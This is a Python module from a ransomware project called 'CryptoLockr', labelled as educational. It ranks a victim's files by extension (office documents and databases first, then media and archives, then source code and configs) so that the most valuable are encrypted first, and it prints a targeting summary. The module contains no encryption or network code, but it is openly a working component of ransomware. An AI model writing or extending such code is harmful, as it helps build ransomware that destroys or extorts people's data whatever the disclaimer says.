"""
CryptoLockr File Type Prioritization Module

This module implements file type prioritization similar to real ransomware,
targeting high-value files first.
For educational purposes only.
"""

from pathlib import Path
from typing import List, Dict


class FilePrioritizer:
    """Manages file type prioritization for encryption."""
    
    # Priority levels (lower number = higher priority)
    PRIORITY_CRITICAL = 1  # Documents, databases
    PRIORITY_HIGH = 2      # Images, archives
    PRIORITY_MEDIUM = 3    # Source code, configs
    PRIORITY_LOW = 4       # Other files
    
    # File extension categories
    FILE_CATEGORIES = {
        'documents': {
            'priority': PRIORITY_CRITICAL,
            'extensions': [
                'doc', 'docx', 'pdf', 'xls', 'xlsx', 'ppt', 'pptx',
                'odt', 'ods', 'odp', 'txt', 'rtf', 'tex', 'wpd'
            ],
            'description': '📄 Office Documents & PDFs'
        },
        'databases': {
            'priority': PRIORITY_CRITICAL,
            'extensions': [
                'sql', 'db', 'sqlite', 'sqlite3', 'mdb', 'accdb',
                'dbf', 'mdf', 'sdf', 'frm', 'ibd'
            ],
            'description': '🗄️  Database Files'
        },
        'images': {
            'priority': PRIORITY_HIGH,
            'extensions': [
                'jpg', 'jpeg', 'png', 'gif', 'bmp', 'tiff', 'tif',
                'svg', 'psd', 'ai', 'raw', 'cr2', 'nef', 'ico'
            ],
            'description': '🖼️  Images & Graphics'
        },
        'archives': {
            'priority': PRIORITY_HIGH,
            'extensions': [
                'zip', 'rar', '7z', 'tar', 'gz', 'bz2', 'xz',
                'iso', 'dmg', 'pkg'
            ],
            'description': '📦 Archives & Backups'
        },
        'code': {
            'priority': PRIORITY_MEDIUM,
            'extensions': [
                'py', 'js', 'java', 'cpp', 'c', 'h', 'cs', 'php',
                'rb', 'go', 'rs', 'swift', 'kt', 'ts', 'jsx', 'tsx'
            ],
            'description': '💻 Source Code'
        },
        'config': {
            'priority': PRIORITY_MEDIUM,
            'extensions': [
                'json', 'xml', 'yaml', 'yml', 'ini', 'conf', 'cfg',
                'env', 'properties', 'toml'
            ],
            'description': '⚙️  Configuration Files'
        },
        'video': {
            'priority': PRIORITY_HIGH,
            'extensions': [
                'mp4', 'avi', 'mkv', 'mov', 'wmv', 'flv', 'webm',
                'mpeg', 'mpg', 'm4v'
            ],
            'description': '🎬 Video Files'
        },
        'audio': {
            'priority': PRIORITY_HIGH,
            'extensions': [
                'mp3', 'wav', 'flac', 'aac', 'm4a', 'ogg', 'wma',
                'opus', 'aiff'
            ],
            'description': '🎵 Audio Files'
        }
    }
    
    def __init__(self):
        """Initialize the file prioritizer."""
        self._build_extension_map()
    
    def _build_extension_map(self):
        """Build a reverse map from extension to priority."""
        self.extension_priority = {}
        self.extension_category = {}
        
        for category, info in self.FILE_CATEGORIES.items():
            priority = info['priority']
            for ext in info['extensions']:
                self.extension_priority[ext] = priority
                self.extension_category[ext] = category
    
    def get_priority(self, file_path: Path) -> int:
        """
        Get priority level for a file.
        
        Args:
            file_path: Path to the file
            
        Returns:
            Priority level (lower = higher priority)
        """
        ext = file_path.suffix.lstrip('.').lower()
        return self.extension_priority.get(ext, self.PRIORITY_LOW)
    
    def get_category(self, file_path: Path) -> str:
        """
        Get category for a file.
        
        Args:
            file_path: Path to the file
            
        Returns:
            Category name or 'other'
        """
        ext = file_path.suffix.lstrip('.').lower()
        return self.extension_category.get(ext, 'other')
    
    def sort_by_priority(self, files: List[Path]) -> List[Path]:
        """
        Sort files by priority (highest priority first).
        
        Args:
            files: List of file paths
            
        Returns:
            Sorted list of file paths
        """
        return sorted(files, key=lambda f: (self.get_priority(f), f.name))
    
    def group_by_category(self, files: List[Path]) -> Dict[str, List[Path]]:
        """
        Group files by category.
        
        Args:
            files: List of file paths
            
        Returns:
            Dictionary mapping category names to file lists
        """
        groups = {}
        for file_path in files:
            category = self.get_category(file_path)
            if category not in groups:
                groups[category] = []
            groups[category].append(file_path)
        return groups
    
    def print_priority_summary(self, files: List[Path]):
        """
        Print a summary of files organized by priority.
        
        Args:
            files: List of file paths
        """
        groups = self.group_by_category(files)
        
        print(f"\n[*] File Prioritization Analysis:")
        print(f"{'='*60}")
        
        # Sort categories by priority
        sorted_categories = sorted(
            [(cat, self.FILE_CATEGORIES.get(cat, {'priority': 4})['priority'])
             for cat in groups.keys()],
            key=lambda x: x[1]
        )
        
        for category, priority in sorted_categories:
            if category in self.FILE_CATEGORIES:
                desc = self.FILE_CATEGORIES[category]['description']
                priority_label = self._get_priority_label(priority)
            else:
                desc = '📁 Other Files'
                priority_label = 'LOW'
            
            file_count = len(groups[category])
            print(f"\n{desc}")
            print(f"   Priority: {priority_label} | Count: {file_count}")
            
            # Show sample files
            for file_path in groups[category][:3]:
                print(f"   • {file_path.name}")
            if file_count > 3:
                print(f"   ... and {file_count - 3} more")
        
        print(f"\n{'='*60}")
    
    def _get_priority_label(self, priority: int) -> str:
        """
        Get human-readable priority label.
        
        Args:
            priority: Priority level
            
        Returns:
            Priority label string
        """
        labels = {
            self.PRIORITY_CRITICAL: 'CRITICAL',
            self.PRIORITY_HIGH: 'HIGH',
            self.PRIORITY_MEDIUM: 'MEDIUM',
            self.PRIORITY_LOW: 'LOW'
        }
        return labels.get(priority, 'UNKNOWN')
    
    @staticmethod
    def get_high_value_extensions() -> List[str]:
        """
        Get list of high-value file extensions.
        
        Returns:
            List of file extensions typically targeted by ransomware
        """
        prioritizer = FilePrioritizer()
        high_value = []
        
        for category, info in prioritizer.FILE_CATEGORIES.items():
            if info['priority'] <= prioritizer.PRIORITY_HIGH:
                high_value.extend(info['extensions'])
        
        return high_value
